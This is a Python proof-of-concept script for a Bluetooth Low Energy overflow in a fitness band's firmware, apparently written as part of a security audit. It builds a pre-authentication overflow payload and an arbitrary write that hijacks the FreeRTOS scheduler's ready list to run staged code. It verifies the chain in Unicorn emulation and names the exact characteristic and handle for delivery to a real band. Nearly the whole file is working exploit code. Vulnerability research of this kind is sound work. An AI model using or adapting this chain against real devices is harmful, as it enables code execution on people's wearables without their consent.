#!/usr/bin/env python3
"""Host-side model + PoC for the BLE app-protocol overflow (AUDIT section W).

Nothing here touches the band.  The script:

1. builds the exact byte stream that the pre-auth command-4 append writes
   (270-byte buffer, state byte, and the ``[0x200541e8]`` pointer);
2. builds the command-17 write that lands a ready-list hijack in the
   scheduler's static data (command 17 is post-auth and is *not* behind the
   ``0x2005beb5`` NFC-present flag that blocks command 25);
3. runs the *real* handlers ``0x86b8`` (cmd 4/17) and the *real* scheduler
   ``0xde220`` inside Unicorn, on top of the boot SRAM snapshot, and asserts
   the hijack is installed.

On the band the entry point is characteristic
``00000011-0000-3512-2118-0009af100700``, value handle ``0x59`` (AUDIT
section W14); both commands are written there write-without-response.

Usage:
    PYTHONPATH=/tmp/opencode/pylibs python3 ble_app_target.py [--no-emu]

Why the addresses are stable:

* ``pxReadyTasksLists`` is a static array at ``0x20003ebc`` (stride 20);
  the hijacked list is priority 4, which is already the highest ready bit on
  a booted band, so neither ``uxTopReadyPriority`` nor ``pxCurrentTCB`` is
  touched and the scheduler's stack-canary check still sees a real TCB.
* ``pxReadyTasksLists[N].uxNumberOfItems`` is a 32-bit count, so the ``u16``
  at ``count+1`` is zero for any count < 256.  That is the command-17
  buffer pointer ``[0x200541e8]`` and it needs no heap-layout knowledge.
"""
from __future__ import annotations

import argparse
import struct
import sys

FLASH_BASE = 0x0000_0000
FLASH_SIZE = 0x0024_0000
SRAM_BASE = 0x2000_0000
SRAM_SIZE = 0x0008_0000
SENTINEL = 0x2007_FFF0

# --- app-protocol context (AUDIT W2) -----------------------------------
CUR = 0x2005_40B2          # u16, bytes already accumulated
BUF = 0x2005_40D5          # assembly buffer, offsets 0..269
STATE = CUR + 0x131        # 0x200541e3
PSLOT25 = CUR + 0x132      # 0x200541e4, command-25 buffer pointer
GPSLOT = CUR + 0x136       # 0x200541e8, command-17 buffer pointer

# --- command-17 arbitrary write ---------------------------------------
# P = pxReadyTasksLists[4].uxNumberOfItems + 1 -> high half of a 32-bit
# count, structurally zero.  command 17 writes at P + 2 + cur, so choosing
# the *same list* keeps the block at 5 bytes: the write only covers the
# count's top byte and pxIndex, and leaves list[2]/list[3] untouched.
GP = 0x2000_3EBC + 4 * 20 + 1           # 0x20003f0d
A = GP + 2                              # 0x20003f0f

# --- scheduler statics (AUDIT W8) -------------------------------------
UX_TOP_READY = 0x2000_3EB4
PX_CURRENT_TCB = 0x2000_3EB8
READY_LISTS = 0x2000_3EBC
LIST4 = READY_LISTS + 4 * 20            # 0x20003f0c
LIST4_PX_INDEX = LIST4 + 4              # 0x20003f10
UX_SCHED_SUSPENDED = 0x2000_3FCC

# --- fake objects, staged inside the 64 KiB append window -------------
BASE = 0x2005_4200
F = BASE + 0x00            # fake ListItem
TNEXT = BASE + 0x20        # fake TCB selected by the scheduler
S = BASE + 0x40            # fake stack (r4..r11, lr)
SHELL = BASE + 0x110       # bit 4 set so PendSV skips the FPU restore
LR = SHELL | 1

BLOCK_LEN = LIST4_PX_INDEX + 4 - A      # 5 bytes
STAGE_LEN = 0x260


def u32(buf: bytearray, addr: int) -> int:
    return struct.unpack_from("<I", buf, addr - SRAM_BASE)[0]


def w32(buf: bytearray, addr: int, val: int) -> None:
    struct.pack_into("<I", buf, addr - SRAM_BASE, val)


def build_stage() -> bytes:
    """Bytes at BUF..BUF+STAGE_LEN-1, written by command 4."""
    st = bytearray(STAGE_LEN)
    st[0x10E] = 0                                  # state byte = not busy
    st[0x10F:0x113] = b"\x00" * 4                  # command-25 slot unused
    st[0x113:0x117] = struct.pack("<I", GP)        # [GPSLOT] = GP

    off = F - BUF
    st[off + 0x00:off + 0x04] = struct.pack("<I", 0)      # xItemValue
    st[off + 0x04:off + 0x08] = struct.pack("<I", F)      # pxNext = self
    st[off + 0x08:off + 0x0C] = struct.pack("<I", F)      # pxPrevious = self
    st[off + 0x0C:off + 0x10] = struct.pack("<I", TNEXT)  # pvOwner
    st[off + 0x10:off + 0x14] = struct.pack("<I", 0)      # pvContainer

    off = TNEXT - BUF
    st[off + 0x00:off + 0x04] = struct.pack("<I", S)      # pxTopOfStack

    off = S - BUF + 8 * 4
    st[off:off + 4] = struct.pack("<I", LR)               # popped into lr

    off = SHELL - BUF
    st[off:off + 16] = b"\x00\xbf" * 8                    # nop; nop; ...
    return bytes(st)


def build_block() -> bytes:
    """Bytes written at A by command 17."""
    blk = bytearray(BLOCK_LEN)                   # [0] = count top byte -> 0
    off = LIST4_PX_INDEX - A                     # 1
    struct.pack_into("<I", blk, off, F)          # list[4].pxIndex = F
    return bytes(blk)


def manifest(stage: bytes, block: bytes) -> None:
    print("== command-4 append (pre-auth, accumulates in 0x200540d5) ==")
    print(f"   total {len(stage)} bytes; state@270=0; [0x200541e8]={GP:#010x}")
    print("== command-17 write (post-auth, no 0x2005beb5 gate) ==")
    print(f"   P={GP:#010x}  A=P+2={A:#010x}  data={len(block)} bytes")
    print(f"   list[4].pxIndex <- {F:#010x} (list[2]/list[3] untouched)")
    print(f"   F->pxNext=F; F->pvOwner={TNEXT:#010x}")
    print(f"   {TNEXT:#010x}->pxTopOfStack={S:#010x};  lr={LR:#010x}")
    print("== trigger ==")
    print("   send command 1 to pend PendSV; scheduler selects list[4] -> F -> TCB")


# ---------------------------------------------------------------------------
# Unicorn harness
# ---------------------------------------------------------------------------
def run_emu(stage: bytes, block: bytes, *, payload: str, sram: str) -> int:
    from unicorn import (UC_ARCH_ARM, UC_HOOK_CODE, UC_MODE_MCLASS,
                         UC_MODE_THUMB, Uc)
    from unicorn.arm_const import (UC_ARM_REG_LR, UC_ARM_REG_PC,
                                   UC_ARM_REG_R0, UC_ARM_REG_R1,
                                   UC_ARM_REG_R2, UC_ARM_REG_SP)

    flash = open(payload, "rb").read()
    ram = bytearray(open(sram, "rb").read())
    assert len(ram) == SRAM_SIZE

    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB | UC_MODE_MCLASS)
    uc.mem_map(FLASH_BASE, FLASH_SIZE)
    uc.mem_write(FLASH_BASE, flash[:FLASH_SIZE])
    uc.mem_map(SRAM_BASE, SRAM_SIZE)
    uc.mem_map(0xE000_0000, 0x0010_0000)
    uc.mem_map(0x5000_0000, 0x0010_0000)
    uc.mem_write(SRAM_BASE, bytes(ram))

    w32(ram, CUR & ~3, 0)                     # fresh session: cur = 0
    uc.mem_write(SRAM_BASE, bytes(ram))

    def skip(addr, r0=None):
        def hook(uc_, _addr, _size, _ud):
            if r0 is not None:
                uc_.reg_write(UC_ARM_REG_R0, r0)
            lr = uc_.reg_read(UC_ARM_REG_LR)
            uc_.reg_write(UC_ARM_REG_PC, lr | 1)
        return hook

    # Gate/log/queue helpers only.  memcpy (0x1496d2) runs for real.
    for addr, r0 in ((0xEF1C, 1), (0x132A4, 0), (0xDDF50, 0),
                     (0x30BD4, 0), (0x76570, 0), (0x16DB30, 1)):
        uc.hook_add(UC_HOOK_CODE, skip(addr, r0), begin=addr, end=addr)

    stopped = {"hit": False}

    def sentinel(uc_, addr, _size, _ud):
        if addr in (SENTINEL, SENTINEL | 1):
            stopped["hit"] = True
            uc_.emu_stop()

    uc.hook_add(UC_HOOK_CODE, sentinel, begin=SENTINEL & ~1, end=SENTINEL | 1)

    def call(entry: int, r0: int, r1: int, r2: int):
        uc.reg_write(UC_ARM_REG_SP, 0x2007_F000)
        uc.reg_write(UC_ARM_REG_R0, r0)
        uc.reg_write(UC_ARM_REG_R1, r1)
        uc.reg_write(UC_ARM_REG_R2, r2)
        uc.reg_write(UC_ARM_REG_LR, SENTINEL | 1)
        stopped["hit"] = False
        uc.emu_start(entry | 1, SENTINEL | 1)
        if not stopped["hit"]:
            raise RuntimeError(f"call {entry:#x} did not return")

    pkt = 0x2007_E000
    conn = 0x2007_E100

    def send(cmd: int, chunk: bytes):
        b = bytearray(0x40)
        struct.pack_into("<H", b, 4, 0x0040)
        struct.pack_into("<H", b, 10, len(chunk) + 1)
        b[12] = cmd
        b[13:13 + len(chunk)] = chunk
        uc.mem_write(pkt, bytes(b))
        call(0x86B8, conn, pkt, 0)

    # ---- stage via command 4, in 20-byte ATT writes -----------------
    for pos in range(0, len(stage), 20):
        send(4, stage[pos:pos + 20])

    cur = struct.unpack("<H", uc.mem_read(CUR, 2))[0]
    assert cur == len(stage), (cur, len(stage))
    gslot = struct.unpack("<I", uc.mem_read(GPSLOT, 4))[0]
    assert gslot == GP, hex(gslot)
    assert uc.mem_read(STATE, 1)[0] == 0

    # ---- command 17 (flag-free append) ------------------------------
    l2_before = bytes(uc.mem_read(READY_LISTS + 2 * 20, 20))
    l3_before = bytes(uc.mem_read(READY_LISTS + 3 * 20, 20))
    l4_count_before = struct.unpack(
        "<I", uc.mem_read(LIST4, 4))[0]
    for pos in range(0, len(block), 20):
        send(17, block[pos:pos + 20])

    ram = bytearray(uc.mem_read(SRAM_BASE, SRAM_SIZE))
    assert u32(ram, UX_TOP_READY) in (0x1F, 0x0F, 0x07, 0x03, 0x01), \
        hex(u32(ram, UX_TOP_READY))
    # 5-byte write: only list[4].pxIndex changes (plus the count's top byte
    # and the handler's u16 counter bump).
    assert bytes(ram[READY_LISTS + 2 * 20 - SRAM_BASE:
                     READY_LISTS + 2 * 20 - SRAM_BASE + 20]) == l2_before
    assert bytes(ram[READY_LISTS + 3 * 20 - SRAM_BASE:
                     READY_LISTS + 3 * 20 - SRAM_BASE + 20]) == l3_before
    assert u32(ram, LIST4) & 0xFF == l4_count_before & 0xFF
    assert u32(ram, LIST4_PX_INDEX) == F
    assert u32(ram, F + 4) == F and u32(ram, F + 12) == TNEXT
    assert u32(ram, TNEXT) == S
    assert u32(ram, S + 32) == LR

    # ---- scheduler --------------------------------------------------
    w32(ram, UX_SCHED_SUSPENDED, 0)          # live scheduler is running
    # A live task stack has not overflowed: its low four words are the
    # 0xa5a5a5a5 fill.  The snapshot may predate that fill.
    tcb = u32(ram, PX_CURRENT_TCB)
    stack = u32(ram, tcb + 0x30)
    for i in range(4):
        w32(ram, stack + 4 * i, 0xA5A5A5A5)
    uc.mem_write(SRAM_BASE, bytes(ram))

    overflow_hook = {"hit": False}

    def on_overflow(uc_, _addr, _size, _ud):
        overflow_hook["hit"] = True
        uc_.emu_stop()

    uc.hook_add(UC_HOOK_CODE, on_overflow, begin=0xCC0, end=0xCC0)
    call(0xDE220, 0, 0, 0)
    assert not overflow_hook["hit"], "stack-overflow hook fired"

    ram = bytearray(uc.mem_read(SRAM_BASE, SRAM_SIZE))
    assert u32(ram, PX_CURRENT_TCB) == TNEXT, hex(u32(ram, PX_CURRENT_TCB))
    assert u32(ram, TNEXT) == S
    assert u32(ram, S + 32) == LR

    print("PASS: cmd4 stage, cmd17 write, and scheduler selection all verified")
    print(f"      pxCurrentTCB = {TNEXT:#010x}, pxTopOfStack = {S:#010x}, lr = {LR:#010x}")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--payload", default="/tmp/opencode/payload.bin")
    ap.add_argument("--sram", default="/tmp/opencode/boot_sram.bin")
    ap.add_argument("--no-emu", action="store_true")
    args = ap.parse_args()

    stage = build_stage()
    block = build_block()
    manifest(stage, block)
    if args.no_emu:
        return 0
    return run_emu(stage, block, payload=args.payload, sram=args.sram)


if __name__ == "__main__":
    sys.exit(main())
